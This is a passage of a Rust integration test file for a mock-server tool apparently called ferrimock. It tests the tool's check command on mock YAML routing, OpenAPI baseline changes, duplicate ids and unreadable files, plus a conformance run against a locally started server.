                "cookies":[],"redirectURL":"","headersSize":-1,"bodySize":-1,
                "content":{"size":2,"mimeType":"application/json","text":"{}"}}}]}}"#,
    )
    .expect("write");
    let mocks = tempfile::tempdir().expect("tempdir");
    let report = run_check(&CheckOptions {
        path: Some(mocks.path().to_path_buf()),
        trace: Some(har),
        ..CheckOptions::default()
    })
    .await
    .expect("run");
    let undecided = report
        .findings
        .iter()
        .find(|f| f.code == "E001")
        .unwrap_or_else(|| panic!("{}", report.render_text()));
    let hint = undecided.fix_hint.as_deref().unwrap_or_default();
    assert!(hint.contains("OpenAPI"), "{hint}");
    assert!(hint.contains("`machines:`"), "{hint}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn deny_unchecked_fails_on_what_the_default_only_reports() {
    let dir = tempfile::tempdir().expect("tempdir");
    std::fs::write(
        dir.path().join("m.yaml"),
        "mocks:\n  - id: blocker\n    priority: 200\n    match: { GET: 'regex:^/api\\b.*$' }\n    response: { json: {} }\n  - id: hidden\n    match: { GET: /api/users }\n    response: { json: {} }\n  - id: free\n    match: { GET: /free }\n    response: { json: {} }\n",
    )
    .expect("write");
    let mut opts = CheckOptions {
        path: Some(dir.path().to_path_buf()),
        ..CheckOptions::default()
    };
    let default = run_check(&opts).await.expect("run");
    assert!(default.is_ok(), "{}", default.render_text());
    assert!(
        !default
            .proofs
            .iter()
            .any(|p| p.subject() == "hidden" && p.claim() == "reachable")
    );
    opts.shared.deny_unchecked = true;
    assert!(!run_check(&opts).await.expect("run").is_ok());
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn openapi_baseline_reports_a_nested_narrowing() {
    let dir = tempfile::tempdir().expect("tempdir");
    let spec = |amount: &str| {
        format!(
            r#"{{"openapi":"3.1.0","info":{{"title":"t","version":"1"}},"paths":{{"/pay":{{"post":{{"operationId":"pay","requestBody":{{"content":{{"application/json":{{"schema":{{"type":"object","properties":{{"amount":{{"type":"{amount}"}}}}}}}}}}}},"responses":{{"200":{{"description":"ok"}}}}}}}}}}}}"#
        )
    };
    let write = |name: &str, text: &str| {
        let path = dir.path().join(name);
        std::fs::write(&path, text).expect("write");
        path
    };
    let old = write("old.json", &spec("number"));
    let same = write("same.json", &spec("number"));
    let narrowed = write("new.json", &spec("integer"));
    let mocks = tempfile::tempdir().expect("tempdir");
    std::fs::write(
        mocks.path().join("m.yaml"),
        "mocks:\n  - id: pay\n    match: { POST: /pay }\n    response: { json: {} }\n",
    )
    .expect("write");
    let compare = async |current: PathBuf| {
        run_check(&CheckOptions {
            path: Some(mocks.path().to_path_buf()),
            openapi: vec![current],
            openapi_baseline: Some(old.clone()),
            ..CheckOptions::default()
        })
        .await
        .expect("run")
    };
    let breaking = compare(narrowed).await;
    assert!(!breaking.is_ok());
    assert!(breaking.findings.iter().any(|f| f.code == "V014"));
    let unchanged = compare(same).await;
    assert!(!unchanged.findings.iter().any(|f| f.code == "V014"));
}

/// The shipped examples are the closest thing to real mocks here: every one of
/// them loads, and no routing question about them is left open.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn shipped_examples_load_and_their_routing_is_decided() {
    let root = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../mocks/examples");
    let mut checked = 0;
    let mut directories = vec![root];
    while let Some(directory) = directories.pop() {
        for entry in std::fs::read_dir(&directory).expect("read examples") {
            let path = entry.expect("entry").path();
            if path.is_dir() {
                // `responses/` holds bodies the mocks refer to, not mocks.
                if !path.ends_with("responses") {
                    directories.push(path);
                }
                continue;
            }
            let report = run_check(&CheckOptions {
                path: Some(path.clone()),
                ..CheckOptions::default()
            })
            .await
            .unwrap_or_else(|e| panic!("{}: {e}", path.display()));
            // They are copied, so what the checker has against them would be too.
            let wrong: Vec<_> = report
                .findings
                .iter()
                .filter(|f| f.severity != ferrimock_verify::DiagnosticSeverity::Info)
                .map(|f| &f.message)
                .collect();
            assert!(wrong.is_empty(), "{}: {wrong:#?}", path.display());
            let open: Vec<_> = report
                .findings
                .iter()
                .filter(|f| {
                    matches!(
                        f.code.as_str(),
                        "E001" | "E002" | "U002" | "U003" | "U004" | "U005"
                    )
                })
                .map(|f| format!("{}: {}", f.code, f.message))
                .collect();
            assert!(open.is_empty(), "{}: {open:#?}", path.display());
            checked += 1;
        }
    }
    assert!(checked >= 15);
}

/// Stops the server when the test ends, however it ends.
struct Served(std::process::Child);

impl Drop for Served {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

/// The mock, the model and the learned machine are three views of one thing.
#[test]
fn the_mock_server_conforms_to_the_machine_it_was_written_with() {
    let examples = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../examples/conformance");
    let orders = examples.join("orders.yaml");
    let port = std::net::TcpListener::bind("127.0.0.1:0")
        .and_then(|l| l.local_addr())
        .unwrap()
        .port();
    let served = Command::new(ferrimock_bin())
        .arg("serve")
        .arg(&orders)
        .args(["--port", &port.to_string()])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .spawn()
        .unwrap();
    let _served = Served(served);
    let up = (0..100).any(|_| {
        std::thread::sleep(std::time::Duration::from_millis(50));
        std::net::TcpStream::connect(("127.0.0.1", port)).is_ok()
    });
    assert!(up, "the mock server did not start");
    let url = format!("http://127.0.0.1:{port}");
    let run = |args: &[&str], file: &std::path::Path| {
        let output = Command::new(ferrimock_bin())
            .args(["check", args[0], &url])
            .arg(file)
            .args(&args[1..])
            .output()
            .unwrap();
        let text = String::from_utf8_lossy(&output.stdout).into_owned();
        let errors = String::from_utf8_lossy(&output.stderr).into_owned();
        (output.status.success(), format!("{text}{errors}"))
    };

    let (passed, text) = run(&["conform"], &orders);
    assert!(passed && text.contains("V105"), "{text}");

    let dir = tempfile::tempdir().unwrap();
    let learned = dir.path().join("learned.yaml");
    let bindings = std::fs::read_to_string(&orders).unwrap();
    let (_, bindings) = bindings.split_once("conformance:").unwrap();
    let (bindings, _) = bindings.split_once("    rules:").unwrap();
    let bindings = format!("name: bindings\nconformance:{bindings}");
    let source = dir.path().join("bindings.yaml");
    std::fs::write(&source, bindings).unwrap();
    let (passed, text) = run(&["learn", "-o", learned.to_str().unwrap()], &source);
    assert!(passed && text.contains("6 states, 5 transitions"), "{text}");
    let (passed, text) = run(&["conform"], &learned);
    assert!(passed && text.contains("V105"), "{text}");

    // A model the server does not follow has to fail the command.
    let wrong = dir.path().join("wrong.yaml");
    let text = std::fs::read_to_string(&learned).unwrap();
    assert!(text.contains("\"ship\": \"shipped\""), "{text}");
    std::fs::write(
        &wrong,
        text.replacen("\"ship\": \"shipped\"", "\"ship\": \"paid\"", 1),
    )
    .unwrap();
    let (passed, text) = run(&["conform"], &wrong);
    assert!(!passed && text.contains("V100"), "{text}");
}

/// Overriding an operation of a `serve:` mount is what its low priority is for.
#[tokio::test]
async fn overriding_a_served_operation_is_not_a_violation() {
    let dir = tempfile::tempdir().unwrap();
    let spec =
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/docs/orders.openapi.yaml");
    std::fs::copy(spec, dir.path().join("orders.openapi.yaml")).unwrap();
    let file = dir.path().join("mocks.yaml");
    let write = |extra: &str| {
        let yaml = format!(
            "world: {{ schemas: [orders.openapi.yaml] }}\nmocks:\n  - {{ id: api, match: {{ url: /v1 }}, serve: rest }}\n  - {{ id: down, match: 'POST /v1/orders', response: {{ status: 503 }} }}\n{extra}"
        );
        std::fs::write(&file, yaml).unwrap();
    };
    let options = CheckOptions {
        path: Some(file.clone()),
        ..CheckOptions::default()
    };
    write("");
    let report = run_check(&options).await.unwrap();
    assert!(report.is_ok(), "{}", report.render_text());
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule == "overridden-operation" && f.subject == "api#createOrder"),
        "{}",
        report.render_text()
    );
    // A hand-written mock behind another one is still dead.
    write("  - { id: dead, priority: 60, match: 'POST /v1/orders', response: { status: 200 } }\n");
    let report = run_check(&options).await.unwrap();
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.code == "V002" && f.subject == "dead")
    );
}

/// A file that cannot be read is named with the line, and nothing else is said.
#[test]
fn an_unreadable_file_is_reported_where_it_breaks() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("broken.yaml"),
        "mocks:\n  - id: a\n    match: 'GET /a'\n    respnse: { body: x }\n",
    )
    .unwrap();
    std::fs::copy(
        PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/docs/orders.openapi.yaml"),
        dir.path().join("orders.openapi.yaml"),
    )
    .unwrap();
    let output = Command::new(ferrimock_bin())
        .args(["check", "-f", "json"])
        .arg(dir.path())
        .output()
        .unwrap();
    assert!(!output.status.success());
    let report: Value = serde_json::from_slice(&output.stdout).unwrap();
    let findings = report["findings"].as_array().unwrap();
    assert!(
        findings.iter().all(|f| f["code"] == "E002"),
        "{findings:#?}"
    );
    assert!(
        findings
            .iter()
            .any(|f| f["location"].as_str().unwrap().contains("broken.yaml")),
        "{findings:#?}"
    );
}

#[test]
fn a_name_used_twice_is_reported() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("twice.yaml");
    std::fs::write(
        &file,
        "mocks:\n  - { id: a, match: 'GET /a', response: { body: x } }\n  - { id: a, match: 'GET /b', response: { body: y } }\n",
    )
    .unwrap();
    let run = |args: &[&str]| {
        Command::new(ferrimock_bin())
            .arg("check")
            .arg(&file)
            .args(args)
            .output()
            .unwrap()
    };
    let output = run(&[]);
    assert!(!output.status.success());
    assert!(String::from_utf8_lossy(&output.stdout).contains("duplicate-id"));
    assert!(run(&["--accept", "duplicate-id"]).status.success());
}
